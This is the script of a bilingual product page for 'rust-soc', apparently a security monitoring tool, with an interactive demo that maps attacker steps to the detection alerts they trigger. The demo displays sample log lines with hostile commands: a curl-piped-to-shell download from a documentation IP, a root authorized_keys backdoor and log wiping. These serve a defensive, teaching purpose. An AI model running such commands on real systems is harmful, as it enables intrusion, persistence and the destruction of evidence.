{
const $ = (id) => document.getElementById(id), root = document.documentElement;
const zh = () => root.dataset.lang === "zh", L = (o) => (zh() ? o.zh : o.en);
const esc = (s) => s.replace(/[&<>"]/g, (c) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;" })[c]);
const RULES = "https://github.com/jinxyo8/rust-soc/blob/v0.9.0/content/sigma/";
const SEV = [{ en: "nothing", zh: "無" }, { en: "low", zh: "低" }, { en: "medium", zh: "中" }, { en: "high", zh: "高" }, { en: "critical", zh: "嚴重" }], CLS = ["", "low", "medium", "high", "critical"];

// ---- You are the attacker ----
// Alerts and cases below are what a rust-soc 0.9.0 server raised for each of the 127 combinations (tools/combos.py).
const MOVES = [
  { en: "Guess SSH passwords, 30 tries", zh: "猜測 SSH 密碼 30 次" },
  { en: "Upload a photo that is really a program, and run it", zh: "上傳偽裝成照片的程式並執行" },
  { en: "Look around: who am I, what runs here", zh: "四處查看：我是誰、有哪些程式" },
  { en: "Download a script and run it", zh: "下載指令碼並執行" },
  { en: "Plant my own key to get back in", zh: "植入自己的金鑰以便再次進入" },
  { en: "Sign in as root with a key", zh: "用金鑰以 root 登入" },
  { en: "Wipe the system logs", zh: "清空系統日誌" },
];
const IP = "198.51.100.23";
// rule name, severity, the move that shows it, the moves that raise it, in the case, technique, file, why, log line
const ALERTS = [
  { n: "SSH password guessing", s: 2, by: [0], own: 1, t: "T1110.001", why: { en: "Your own rule: ten or more failed passwords from one address against one machine.", zh: "你自己的規則：同一位址對同一台機器輸入錯誤密碼十次以上。" }, log: `Failed password for root from ${IP} port 41000 ssh2` },
  { n: "PHP File Run From an Upload Folder", s: 3, by: [1], out: 1, t: "T1505.003", f: "cloud/web_shell_in_upload_dir.yml", why: { en: "Upload folders should hold pictures, not programs. This alert stays outside the case because a web log does not say which machine wrote it.", zh: "上傳資料夾應該只放圖片，不該有程式。這則告警不會歸入案件，因為網站日誌沒有寫明來自哪台機器。" }, log: "GET /uploads/avatar.php 200" },
  { n: "Web Server Account Started a Shell", s: 3, by: [2, 3, 4], t: "T1059.004", f: "linux/linux_web_user_shell.yml", why: { en: "The account that serves web pages started a command shell. A website rarely needs one.", zh: "負責提供網頁的帳號啟動了指令殼層，網站很少需要這麼做。" }, log: "" },
  { n: "Many Discovery Tools Run by One Account", s: 1, by: [2], t: "T1033", f: "correlation/linux_discovery_burst.yml", why: { en: "Five different look-around programs in ten minutes. Administrators do this too, so it is only a low alert.", zh: "十分鐘內執行了五種查看系統的程式。管理員也會這樣做，因此只是低級別告警。" }, log: "whoami · id · uname -a · ps aux · ss -tlnp" },
  { n: "Download Piped Into a Shell", s: 2, by: [3], t: "T1105", f: "linux/linux_download_piped_to_shell.yml", why: { en: "A script went from the internet straight into a shell without being saved. Coin miners often arrive this way.", zh: "指令碼從網路直接送進殼層執行，沒有存檔。挖礦程式常以這種方式進入。" }, log: "sh -c curl -fsSL http://203.0.113.50/ldr.sh | sh" },
  { n: "Command Changes SSH authorized_keys", s: 3, by: [4], t: "T1098.004", f: "linux/linux_exec_authorized_keys.yml", why: { en: "A command wrote to the file that says whose keys may sign in.", zh: "有指令寫入了決定哪些金鑰可以登入的檔案。" }, log: "sudo tee -a /root/.ssh/authorized_keys" },
  { n: "Web Server Shell Followed by an SSH Key Change", s: 4, by: [4], t: "T1505.003", f: "correlation/linux_web_shell_then_ssh_key.yml", why: { en: "Two signals joined: the web account opened a shell, and within ten minutes a sign-in key changed on the same machine. That is a break-in turning into lasting access.", zh: "兩個訊號合併：網站帳號開啟殼層，十分鐘內同一台機器的登入金鑰又被變更。這表示入侵者正在取得長期存取權。" }, log: "sh -c echo 'ssh-ed25519 …' | sudo tee -a /root/.ssh/authorized_keys" },
  { n: "SSH Login as Root", s: 3, by: [5], t: "T1078.003", f: "linux/linux_ssh_root_login.yml", why: { en: "Someone signed in directly as the all-powerful account. Administrators should use their own name.", zh: "有人直接以最高權限帳號登入。管理員應使用自己的帳號。" }, log: `Accepted publickey for root from ${IP} port 50122 ssh2: ED25519 SHA256:EXAMPLE` },
  { n: "First SSH Login from a Source Address for a User", s: 1, by: [5], t: "T1078", f: "linux/linux_first_ssh_source_for_user.yml", why: { en: "This account has not signed in from this address in the last 30 days.", zh: "此帳號過去 30 天內未曾從這個位址登入。" }, log: `Accepted publickey for root from ${IP} port 50122 ssh2: ED25519 SHA256:EXAMPLE` },
  { n: "System Logs Deleted or Emptied", s: 3, by: [6], t: "T1070.002", f: "linux/linux_logs_cleared.yml", why: { en: "The log lines had already been sent to rust-soc, so wiping them on the machine hid nothing and raised one more alert.", zh: "日誌早已送到 rust-soc，因此在機器上清空並未隱藏任何事，反而多了一則告警。" }, log: "truncate -s 0 /var/log/auth.log /var/log/syslog" },
];
const SHELL_LOG = { 2: "sh -c whoami; id; uname -a; ps aux; ss -tlnp", 3: "sh -c curl -fsSL http://203.0.113.50/ldr.sh | sh", 4: "sh -c echo 'ssh-ed25519 …' | sudo tee -a /root/.ssh/authorized_keys" };
// Case per combination, without and with the extra rule: severity digit, number of alerts in hex; 00 is no case.
const CASES = ["0000000032323232323232324343434343434343444444444444444445454545323232324444444444444444454545454545454546464646464646464747474700000000434343434343434344444444444444444545454545454545464646464343434345454545454545454646464646464646474747474747474748484848", "0000000032433243324332434344434443444344444544454445444545464546324332434445444544454445454645464546454646474647464746474748474800320032434443444344434444454445444544454546454645464546464746474344434445464546454645464647464746474647474847484748474848494849"];
const PRE = [
  { m: 126, en: "The whole break-in", zh: "完整入侵" },
  { m: 32, en: "Only a stolen key", zh: "只用竊得的金鑰" },
  { m: 1, en: "Only guess passwords", zh: "只猜密碼" },
];
let m = 2 | 4 | 16 | 32, own = 0, sel = 6, timer = 0;
$("scale").insertAdjacentHTML("afterbegin", Array.from({ length: 41 }, (_, i) => `<u class="${i % 10 ? "" : "big"}" style="left:${i * 2.5}%"></u>`).join(""));
const on = (k) => (m >> k) & 1;
const fired = () => ALERTS.map((a, i) => ({ ...a, i, at: a.by.find(on) })).filter((a) => a.at !== undefined && (!a.own || own));
const tag = (s) => `<i class="sv ${CLS[s]}">${L(SEV[s])}</i>`;

function draw() {
  const f = fired(), worst = Math.max(0, ...f.map((a) => a.s)), cs = CASES[own].substr(m * 2, 2), cSev = +cs[0], cN = parseInt(cs[1], 16);
  $("presets").innerHTML = PRE.map((p) => `<button type="button" data-p="${p.m}">${L(p)}</button>`).join("") + `<button type="button" data-p="play">${L({ en: "Play step by step", zh: "逐步播放" })}</button>`;
  $("needle").style.left = Math.max(cSev, worst) * 25 + "%";
  $("levels").innerHTML = SEV.map((s, i) => `<span class="${i === Math.max(cSev, worst) ? "on" : ""}">${L(s)}</span>`).join("");
  const n = f.length;
  $("read").textContent = !m ? L({ en: "You have done nothing yet. Switch on a step.", zh: "你還沒有任何動作，請開啟一個步驟。" })
    : !n ? L({ en: "No alert. Your password guessing went unnoticed.", zh: "沒有告警。你的密碼猜測沒有被發現。" })
    : zh() ? `${n} 則告警，最高級別為「${SEV[worst].zh}」，${cN ? `${cN} 則歸入同一個案件。` : "尚未形成案件。"}`
    : `${n > 1 ? `${n} alerts, the worst is` : "One alert, level"} ${SEV[worst].en}. ${cN ? `${cN === n ? (n === 2 ? "Both are" : "All are") : cN + " of them are"} in one case.` : "No case yet: that takes two alerts about one machine."}`;
  if (!f.some((a) => a.i === sel) && sel !== "gap") sel = m === 1 && !own ? "gap" : f.length ? f.reduce((a, b) => (b.s > a.s ? b : a)).i : -1;
  if (sel === "gap" && (own || !on(0))) sel = f.length ? f.reduce((a, b) => (b.s > a.s ? b : a)).i : -1;
  $("moves").innerHTML = MOVES.map((v, k) => `<li><button type="button" class="mv" data-k="${k}" aria-pressed="${!!on(k)}"><span>${L(v)}</span><i></i></button><div class="als">${f.filter((a) => a.at === k).map((a) => `<button type="button" class="al" data-a="${a.i}" aria-pressed="${sel === a.i}">${tag(a.s)} ${a.n}</button>`).join("")}${k === 0 && on(0) && !own ? `<button type="button" class="al" data-a="gap" aria-pressed="${sel === "gap"}">${L({ en: "No alert. Why?", zh: "沒有告警，為什麼？" })}</button>` : ""}</div></li>`).join("");
  $("case").className = "case" + (cN ? "" : " no");
  $("case").innerHTML = cN ? (zh() ? `案件：Host web01: related alerts ${tag(cSev)} 優先級 P${5 - cSev}，${cN} 則告警${cSev > Math.max(...f.filter((a) => !a.out).map((a) => a.s)) ? "。三條以上規則命中，因此案件提高一級。" : "。"}` : `Case: Host web01: related alerts ${tag(cSev)} priority P${5 - cSev}, ${cN} alerts.${cSev > Math.max(...f.filter((a) => !a.out).map((a) => a.s)) ? " Three or more rules agree, so the case is raised one level." : ""}`) : L({ en: "No case", zh: "沒有案件" });
  detail();
}
function detail() {
  const d = $("detail"), a = ALERTS[sel];
  if (sel === "gap") {
    d.innerHTML = `<h3>${L({ en: "A real blind spot", zh: "真正的盲點" })}</h3><p>${L({ en: "Version 0.9.0 stores all 30 failed sign-ins but ships no rule that counts them. You can add one in a minute. The setup guide below has the exact rule used here.", zh: "0.9.0 版會保存全部 30 次失敗的登入，但沒有內建計算次數的規則。你可以在一分鐘內加上，下方安裝指南列有此處使用的規則。" })}</p><button type="button" id="addown">${L({ en: "Add that rule", zh: "加入這條規則" })}</button>`;
  } else if (!a) d.innerHTML = `<p>${L({ en: "Alerts you select appear here with the log line that caused them.", zh: "選取的告警會顯示在這裡，並附上觸發它的日誌。" })}</p>`;
  else {
    const at = a.by.find(on), log = a.log || SHELL_LOG[at] || "";
    d.innerHTML = `<h3>${tag(a.s)} ${a.n}</h3><p>${L(a.why)}</p><pre><code>${esc(log)}</code></pre><p>${a.f ? `<a href="${RULES + a.f}">${L({ en: "Read this rule", zh: "閱讀這條規則" })}</a>` : `<a href="#setup">${L({ en: "See this rule in the setup guide", zh: "在安裝指南中查看這條規則" })}</a>`} · MITRE ATT&amp;CK ${a.t}${a.own ? ` · <a href="#try" id="dropown">${L({ en: "Remove it again", zh: "再次移除" })}</a>` : ""}</p>`;
  }
}
const stop = () => { clearInterval(timer); timer = 0; };
const refocus = (sels) => { for (const s of sels) { const e = document.querySelector(s); if (e) return e.focus({ preventScroll: true }); } };
$("try").addEventListener("click", (e) => {
  const b = e.target.closest("button,#dropown"); if (!b) return;
  if (b.dataset.p === "play") {
    stop(); const all = [1, 2, 3, 4, 5, 6]; m = 0; sel = -1; draw();
    timer = setInterval(() => { const k = all.shift(); if (k === undefined) return stop(); m |= 1 << k; sel = -1; draw(); }, 1100);
    return refocus(['[data-p="play"]']);
  }
  stop();
  if (b.dataset.p) { m = +b.dataset.p; sel = -1; draw(); refocus([`[data-p="${b.dataset.p}"]`]); }
  else if (b.dataset.k) { m ^= 1 << +b.dataset.k; if (on(+b.dataset.k)) sel = -1; draw(); refocus([`[data-k="${b.dataset.k}"]`]); }
  else if (b.dataset.a) { sel = b.dataset.a === "gap" ? "gap" : +b.dataset.a; draw(); refocus([`[data-a="${b.dataset.a}"]`]); }
  else if (b.id === "addown") { own = 1; sel = 0; draw(); refocus(['[data-a="0"]']); }
  else if (b.id === "dropown") { e.preventDefault(); own = 0; sel = "gap"; draw(); refocus(["#addown"]); }
});

// ---- The real screens ----
const STOPS = [
  { h: "#cases/01a2a817-c8da-7641-9402-9e4ecb612461", en: "One case", zh: "一個案件", s: { en: "The break-in on web01. Nine alerts landed in one critical case, with a task list and the notes of an analyst called alice.", zh: "web01 遭入侵。九則告警歸入同一個嚴重案件，並附有任務清單與分析師 alice 的備註。" } },
  { h: "#alerts", en: "Alert queue", zh: "告警佇列", s: { en: "Everything new. Select a row to see the log lines behind it. A response plan waits at the top for someone to approve it.", zh: "所有新告警。選取一列即可查看背後的日誌。最上方有一項回應計畫等待核准。" } },
  { h: "#entity/host%3Aweb01", en: "One machine", zh: "一台機器", s: { en: "What rust-soc knows about web01: who owns it, how important it is, who signs in and which alerts it raised.", zh: "rust-soc 對 web01 的了解：負責人、重要性、誰會登入，以及發出過哪些告警。" } },
  { h: "#entity/agent%3Areviewer", en: "An AI agent", zh: "一個 AI 代理", s: { en: "A coding agent on a developer's machine: what it may do, what it did in the last day, and the credentials it read.", zh: "開發者機器上的程式代理：允許做什麼、過去一天做了什麼，以及讀取了哪些憑證。" } },
  { h: "#discover", en: "Raw logs", zh: "原始日誌", s: { en: "Every event, newest first. Pick a source at the top or a field on the left to narrow it down.", zh: "所有事件，最新的在前。選擇上方來源或左側欄位即可縮小範圍。" } },
  { h: "#coverage", en: "Blind spots", zh: "盲點", s: { en: "The MITRE ATT&CK map: techniques your rules can see with the logs that arrive now, and the many no rule covers.", zh: "MITRE ATT&CK 圖：依目前收到的日誌，規則看得到哪些技術，以及許多尚無規則涵蓋的技術。" } },
];
let stopAt = 0, appReady = false;
const app = $("app");
const tell = (o) => { if (appReady) app.contentWindow.postMessage({ rustSoc: o }, "*"); };
const theme = () => root.dataset.theme || "";
const drawStops = () => { $("stops").innerHTML = STOPS.map((s, i) => `<button type="button" data-i="${i}" aria-pressed="${i === stopAt}">${L(s)}</button>`).join(""); $("say").textContent = L(STOPS[stopAt].s); };
$("stops").addEventListener("click", (e) => { const b = e.target.closest("button"); if (!b) return; stopAt = +b.dataset.i; drawStops(); tell({ hash: STOPS[stopAt].h }); refocus([`[data-i="${stopAt}"]`]); });
addEventListener("message", (e) => { if (e.source === app.contentWindow && e.data && e.data.rustSoc === "ready") { appReady = true; tell({ lang: zh() ? "zh" : "en", theme: theme(), hash: STOPS[stopAt].h }); } });
new MutationObserver(() => tell({ theme: theme() })).observe(root, { attributes: true, attributeFilter: ["data-theme"] });
const setMax = (v) => { $("win").classList.toggle("max", v); document.body.style.overflow = v ? "hidden" : ""; };
$("full").onclick = () => setMax(!$("win").classList.contains("max"));
addEventListener("keydown", (e) => { if (e.key === "Escape") setMax(false); });

// ---- Replay results, from content/harness/*/REPORT.md at v0.9.0 ----
const RUNS = [
  { en: "Coin miner on a Linux server", zh: "Linux 伺服器遭植入挖礦程式", ok: 14, may: 0 },
  { en: "Looking around and stealing cloud keys", zh: "探查系統並竊取雲端金鑰", ok: 16, may: 0 },
  { en: "Break-in through a web portal", zh: "經由網站入口入侵", ok: 11, may: 3 },
  { en: "Misused AI agents", zh: "遭濫用的 AI 代理", ok: 10, may: 0 },
];
const drawBars = () => { $("bars").innerHTML = RUNS.map((r) => `<div class="row"><span>${L(r)}</span><div class="track" aria-hidden="true">${"<i></i>".repeat(r.ok)}${'<i class="maybe"></i>'.repeat(r.may)}</div><span>${zh() ? `${r.ok + r.may} 步中 ${r.ok} 步${r.may ? `，${r.may} 步待確認` : ""}` : `${r.ok} of ${r.ok + r.may} steps${r.may ? `, ${r.may} unclear` : ""}`}</span></div>`).join(""); };

// ---- Copy buttons, language ----
for (const p of document.querySelectorAll(".steps pre,.more pre")) {
  const w = document.createElement("div"); w.className = "cb"; p.replaceWith(w); w.append(p);
  const b = document.createElement("button"); b.type = "button"; b.className = "copy"; w.append(b);
  b.onclick = async () => {
    try { await navigator.clipboard.writeText(p.textContent); b.textContent = L({ en: "Copied", zh: "已複製" }); }
    catch (_) { const r = document.createRange(); r.selectNodeContents(p); const s = getSelection(); s.removeAllRanges(); s.addRange(r); b.textContent = L({ en: "Selected, now copy it", zh: "已選取，請複製" }); }
    setTimeout(label, 2000);
  };
}
const label = () => { for (const b of document.querySelectorAll(".copy")) b.textContent = L({ en: "Copy", zh: "複製" }); };
const all = () => { draw(); drawStops(); drawBars(); label(); document.title = L({ en: "Introducing rust-soc", zh: "認識 rust-soc" }); };
$("lang").onclick = () => {
  root.dataset.lang = zh() ? "en" : "zh"; root.lang = zh() ? "zh-Hant" : "en";
  try { localStorage.setItem("rs_lang", root.dataset.lang); } catch (_) {}
  all(); tell({ lang: root.dataset.lang });
};
all();
}
